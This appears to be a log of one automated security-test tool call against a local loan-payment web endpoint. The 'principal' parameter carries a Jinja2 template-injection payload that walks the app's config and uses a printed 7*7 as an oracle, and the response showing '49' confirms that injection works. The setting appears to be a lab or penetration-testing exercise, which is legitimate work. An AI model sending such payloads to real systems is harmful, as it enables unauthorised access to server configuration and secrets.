# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-16
- **Identifier**: uri_key_value_slash_oracle
- **Call ID**: 3JDVJiIjurMh2tp7qF0zkGHdjuN

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
keyword: "49"
method: GET
query-params: principal={%for k in config%}{%if 'URI' in k%}{%if '/' in ('%(' ~ k ~ ')s' % config)%}{%print(1)%}{%endif%}{%endif%}{%endfor%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (528 bytes):
GET /total_loan_payments?principal=%7B%25for+k+in+config%25%7D%7B%25if+%27URI%27+in+k%25%7D%7B%25if+%27%2F%27+in+%28%27%25%28%27+~+k+~+%27%29s%27+%25+config%29%25%7D%7B%25print%281%29%25%7D%7B%25endif%25%7D%7B%25endif%25%7D%7B%25endfor%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 122ns, connect: 225.453µs, server: 6.023827ms, total: 7.616775ms
[info] response: HTTP/1.1 200 OK (body size: 133)
[info] response packet [size:376] saved to /home/djx/yakit-projects/temp/http-response-1914257008.txt
[info] response packet (376 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 06:45:56 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 133


        { "loan_principal": "49" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
[info] searching keyword pattern: 49
[info] keyword match:
   9 | Content-Length: 133
  10 | 
  11 | 
  12 >         { "loan_principal": "49" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
                                     ^~~                                                                                          
  13 |         

``````````

## STDERR

(empty)
